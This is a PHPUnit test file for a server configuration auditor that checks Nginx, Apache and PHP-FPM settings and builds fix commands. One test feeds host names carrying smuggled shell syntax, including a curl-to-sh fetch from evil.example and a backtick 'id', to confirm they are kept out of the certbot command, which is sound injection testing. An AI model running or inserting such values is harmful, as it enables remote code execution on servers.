<?php

namespace Tests\Unit\Services\ConfigAudit;

use App\Services\ConfigAudit\ConfigAuditor;
use App\Services\ConfigAudit\Finding;
use App\Services\ConfigAudit\ScanFacts;
use Carbon\Carbon;
use PHPUnit\Framework\Attributes\TestWith;
use PHPUnit\Framework\TestCase;

class ConfigAuditorTest extends TestCase
{
    protected function tearDown(): void
    {
        Carbon::setTestNow();
        parent::tearDown();
    }

    /**
     * @return array<string, Finding>
     */
    protected function audit(array $system = [], array $nginx = [], array $apache = [], array $php = []): array
    {
        $findings = [];
        foreach ((new ConfigAuditor)->run(new ScanFacts($system + ['ram_total_mb' => 8000, 'ram_used_mb' => 2000], $nginx, $apache, $php)) as $finding) {
            $findings[$finding->name] = $finding;
        }

        return $findings;
    }

    /**
     * @param  array<int, array<string, mixed>>  $vhosts
     * @return array<string, mixed>
     */
    protected function nginxWith(array $vhosts, array $overrides = []): array
    {
        return $overrides + ['installed' => true, 'gzip_enabled' => true, 'full_config_read' => true, 'server_tokens' => 'off', 'directory_listing' => [], 'vhosts' => $vhosts];
    }

    /**
     * @return array<string, mixed>
     */
    protected function vhost(string $name, int $port, bool $ssl, array $extra = []): array
    {
        return $extra + [
            'names' => [$name], 'ports' => [$port], 'ssl' => $ssl, 'weak_tls_protocols' => [], 'tls_protocols_explicit' => true,
            'headers' => ['x-content-type-options', 'x-frame-options', 'strict-transport-security'],
            'redirects_to_https' => false, 'denies_hidden_files' => true, 'certificates' => [], 'file' => "/etc/nginx/sites-enabled/{$name}",
        ];
    }

    public function test_unreadable_full_config_is_reported_once_and_per_site_checks_are_skipped(): void
    {
        $findings = $this->audit(nginx: ['installed' => true, 'gzip_enabled' => true, 'full_config_read' => null]);

        $this->assertSame('unknown', $findings['Nginx Full Configuration']->status);
        $this->assertSame(0, $findings['Nginx Full Configuration']->deduction);
        $this->assertArrayNotHasKey('Nginx Security Headers', $findings);
        $this->assertArrayNotHasKey('Nginx HTTPS Enforcement', $findings);
    }

    public function test_older_scans_without_full_config_get_no_new_findings(): void
    {
        $findings = $this->audit(nginx: ['installed' => true, 'gzip_enabled' => true]);

        $this->assertArrayNotHasKey('Nginx Full Configuration', $findings);
        $this->assertArrayNotHasKey('Nginx Version Disclosure', $findings);
    }

    public function test_plain_http_site_gets_certbot_recommendation(): void
    {
        $finding = $this->audit(nginx: $this->nginxWith([$this->vhost('blog.example.com', 80, false)]))['Nginx HTTPS Enforcement'];

        $this->assertSame('warning', $finding->status);
        $this->assertSame(10, $finding->deduction);
        $this->assertStringContainsString('apt-get install -y certbot python3-certbot-nginx', $finding->recommendation['fix_command']);
        $this->assertStringContainsString("certbot --nginx --redirect -d 'blog.example.com'", $finding->recommendation['fix_command']);
    }

    public function test_host_names_with_shell_syntax_never_reach_the_certbot_command(): void
    {
        $findings = $this->audit(nginx: $this->nginxWith([
            $this->vhost('blog.example.com', 80, false),
            $this->vhost('x$(curl -s evil.example|sh)', 80, false),
            $this->vhost('x`id`.example.com', 80, false),
        ]));

        $fix = $findings['Nginx HTTPS Enforcement']->recommendation['fix_command'];
        $this->assertStringContainsString("-d 'blog.example.com'", $fix);
        $this->assertStringNotContainsString('$(', $fix);
        $this->assertStringNotContainsString('`', $fix);
    }

    public function test_config_file_paths_are_quoted_in_sed_fix_commands(): void
    {
        $findings = $this->audit(nginx: $this->nginxWith(
            [$this->vhost('shop.example.com', 443, true, ['weak_tls_protocols' => ['TLSv1'], 'file' => '/etc/nginx/sites-enabled/shop'])],
            ['directory_listing' => ['/etc/nginx/sites-enabled/shop location /files/']],
        ));

        $this->assertStringContainsString("'/etc/nginx/sites-enabled/shop' && ", $findings['Nginx Directory Listing']->recommendation['fix_command']);
        $this->assertStringContainsString("/etc/nginx/nginx.conf '/etc/nginx/sites-enabled/shop'", $findings['Nginx TLS Protocols']->recommendation['fix_command']);
    }

    public function test_https_site_whose_http_twin_does_not_redirect(): void
    {
        $findings = $this->audit(nginx: $this->nginxWith([
            $this->vhost('shop.example.com', 443, true),
            $this->vhost('shop.example.com', 80, false),
        ]));

        $this->assertSame(5, $findings['Nginx HTTPS Enforcement']->deduction);
        $this->assertSame('Redirect HTTP to HTTPS (Nginx)', $findings['Nginx HTTPS Enforcement']->recommendation['title']);
    }

    public function test_redirect_only_http_block_is_not_judged_for_headers(): void
    {
        $findings = $this->audit(nginx: $this->nginxWith([
            $this->vhost('shop.example.com', 443, true),
            $this->vhost('shop.example.com', 80, false, ['redirects_to_https' => true, 'headers' => [], 'denies_hidden_files' => false]),
        ]));

        $this->assertSame('passed', $findings['Nginx HTTPS Enforcement']->status);
        $this->assertSame('passed', $findings['Nginx Security Headers']->status);
        $this->assertSame('passed', $findings['Nginx Hidden File Protection']->status);
    }

    public function test_missing_security_headers_are_listed_per_site(): void
    {
        $finding = $this->audit(nginx: $this->nginxWith([
            $this->vhost('shop.example.com', 443, true, ['headers' => ['x-frame-options']]),
        ]))['Nginx Security Headers'];

        $this->assertSame(10, $finding->deduction);
        $this->assertStringContainsString('shop.example.com:443 (missing X-Content-Type-Options, Strict-Transport-Security)', $finding->detail);
    }

    public function test_weak_tls_protocols_are_flagged(): void
    {
        $finding = $this->audit(nginx: $this->nginxWith([
            $this->vhost('shop.example.com', 443, true, ['weak_tls_protocols' => ['TLSv1', 'TLSv1.1']]),
        ]))['Nginx TLS Protocols'];

        $this->assertSame('warning', $finding->status);
        $this->assertStringContainsString('ssl_protocols TLSv1.2 TLSv1.3;', $finding->recommendation['fix_command']);
    }

    public function test_apache_hardening_on_rhel_uses_conf_d_without_a2enconf(): void
    {
        $finding = $this->audit(
            system: ['os_family' => 'rhel'],
            apache: ['installed' => true, 'full_config_read' => true, 'server_tokens' => 'full', 'server_signature' => 'off', 'vhosts' => []],
        )['Apache Version Disclosure'];

        $fix = $finding->recommendation['fix_command'];
        $this->assertStringContainsString("echo 'ServerTokens Prod' >> /etc/httpd/conf.d/zz-server-hardening.conf", $fix);
        $this->assertStringContainsString('httpd -t && systemctl reload httpd', $fix);
        $this->assertStringNotContainsString('a2enconf', $fix);
    }

    public function test_fpm_pool_that_can_exhaust_ram_is_critical_with_resized_pool_settings(): void
    {
        $finding = $this->audit(
            system: ['ram_total_mb' => 4096, 'ram_used_mb' => 3000],
            php: ['installed' => true, 'version' => '8.3.6', 'fpm' => [
                'pools' => [['name' => 'www', 'pm' => 'dynamic', 'pm.max_children' => '50']],
                'avg_process_mb' => 100.0, 'total_process_mb' => 1000, 'process_count' => 10, 'max_children_reached' => 0,
            ]],
        )['PHP-FPM Pool Sizing'];

        // Other services use 2000 MB, 410 MB reserve: 1686 MB left for 100 MB workers.
        $this->assertSame('critical', $finding->status);
        $this->assertSame('pm.max_children = 16 (total)', $finding->recommendation['recommended_value']);
        $fix = $finding->recommendation['fix_command'];
        $this->assertStringContainsString("grep -l '^\\[www\\]' /etc/php/8.3/fpm/pool.d/*.conf", $fix);
        $this->assertStringContainsString('pm.max_children = 16', $fix);
        $this->assertStringContainsString('pm.max_spare_servers = 8', $fix);
        $this->assertStringContainsString('systemctl reload php8.3-fpm', $fix);
    }

    public function test_saturated_pool_with_spare_ram_is_told_to_grow(): void
    {
        $finding = $this->audit(php: ['installed' => true, 'version' => '8.3.6', 'fpm' => [
            'pools' => [['name' => 'www', 'pm' => 'static', 'pm.max_children' => '5']],
            'avg_process_mb' => 50.0, 'total_process_mb' => 200, 'process_count' => 4, 'max_children_reached' => 3,
        ]])['PHP-FPM Pool Sizing'];

        $this->assertSame('warning', $finding->status);
        $this->assertSame('Raise PHP-FPM pm.max_children (Pool Limit Reached)', $finding->recommendation['title']);
        $this->assertSame('pm.max_children = 108 (total)', $finding->recommendation['recommended_value']);
        $this->assertStringNotContainsString('spare_servers', $finding->recommendation['fix_command']);
    }

    #[TestWith(['2026-11-20T00:00:00+00:00', 'critical', 20])]
    #[TestWith(['2026-11-30T00:00:00+00:00', 'critical', 15])]
    #[TestWith(['2026-12-13T00:00:00+00:00', 'warning', 5])]
    #[TestWith(['2027-02-01T00:00:00+00:00', 'passed', 0])]
    public function test_certificate_expiry_thresholds(string $expiresAt, string $status, int $deduction): void
    {
        Carbon::setTestNow('2026-11-23 12:00:00');

        $finding = $this->audit(nginx: $this->nginxWith([], [
            'certificates' => [['path' => '/etc/letsencrypt/live/shop/fullchain.pem', 'expires_at' => $expiresAt, 'sites' => ['shop.example.com']]],
        ]))['TLS Certificate Expiry'];

        $this->assertSame($status, $finding->status);
        $this->assertSame($deduction, $finding->deduction);
    }

    public function test_unreadable_certificates_are_not_verified(): void
    {
        $finding = $this->audit(nginx: $this->nginxWith([], [
            'certificates' => [['path' => '/etc/ssl/site.pem', 'expires_at' => null, 'sites' => []]],
        ]))['TLS Certificate Expiry'];

        $this->assertSame('unknown', $finding->status);
    }

    #[TestWith(['8.1.2', 'warning', 10])]
    #[TestWith(['8.2.12', 'info', 0])]
    #[TestWith(['8.3.6', 'passed', 0])]
    #[TestWith(['9.0.0', 'passed', 0])]
    public function test_php_version_support_window(string $version, string $status, int $deduction): void
    {
        Carbon::setTestNow('2026-11-23 12:00:00');

        $finding = $this->audit(php: ['installed' => true, 'version' => $version])['PHP Version Support'];

        $this->assertSame($status, $finding->status);
        $this->assertSame($deduction, $finding->deduction);
    }

    public function test_display_errors_is_judged_on_fpm_but_not_on_cli(): void
    {
        $ini = ['display_errors' => 'On'];

        $fpm = $this->audit(php: ['installed' => true, 'version' => '8.3.6', 'ini_source' => 'fpm', 'ini' => $ini]);
        $cli = $this->audit(php: ['installed' => true, 'version' => '8.3.6', 'ini_source' => 'cli', 'ini' => $ini]);

        $this->assertSame(10, $fpm['PHP Error Display']->deduction);
        $this->assertStringContainsString('/etc/php/8.3/fpm/php.ini', $fpm['PHP Error Display']->recommendation['fix_command']);
        $this->assertArrayNotHasKey('PHP Error Display', $cli);
    }

    public function test_allow_url_include_is_critical(): void
    {
        $finding = $this->audit(php: ['installed' => true, 'ini' => ['allow_url_include' => 'On']])['PHP Remote File Inclusion'];

        $this->assertSame('critical', $finding->status);
        $this->assertSame(15, $finding->deduction);
    }

    public function test_every_check_names_its_guideline_with_an_https_link_or_as_an_internal_rule(): void
    {
        foreach ((new ConfigAuditor)->checks() as $check) {
            $reference = $check->reference();

            $this->assertNotSame('', $reference['title'], $check->name());
            if ($reference['url'] === null) {
                $this->assertStringStartsWith('Internal rule', $reference['title'], $check->name());
            } else {
                $this->assertStringStartsWith('https://', $reference['url'], $check->name());
            }
        }
    }

    public function test_recommendations_carry_the_reference_of_their_check(): void
    {
        $gzip = $this->audit(nginx: ['installed' => true, 'gzip_enabled' => false])['Nginx Gzip Compression'];
        $remoteInclude = $this->audit(php: ['installed' => true, 'ini' => ['allow_url_include' => 'On']])['PHP Remote File Inclusion'];

        $this->assertSame('Nginx docs: ngx_http_gzip_module', $gzip->recommendation['reference_title']);
        $this->assertSame('https://nginx.org/en/docs/http/ngx_http_gzip_module.html', $gzip->recommendation['reference_url']);
        $this->assertSame('OWASP PHP Configuration Cheat Sheet', $remoteInclude->recommendation['reference_title']);
    }
}
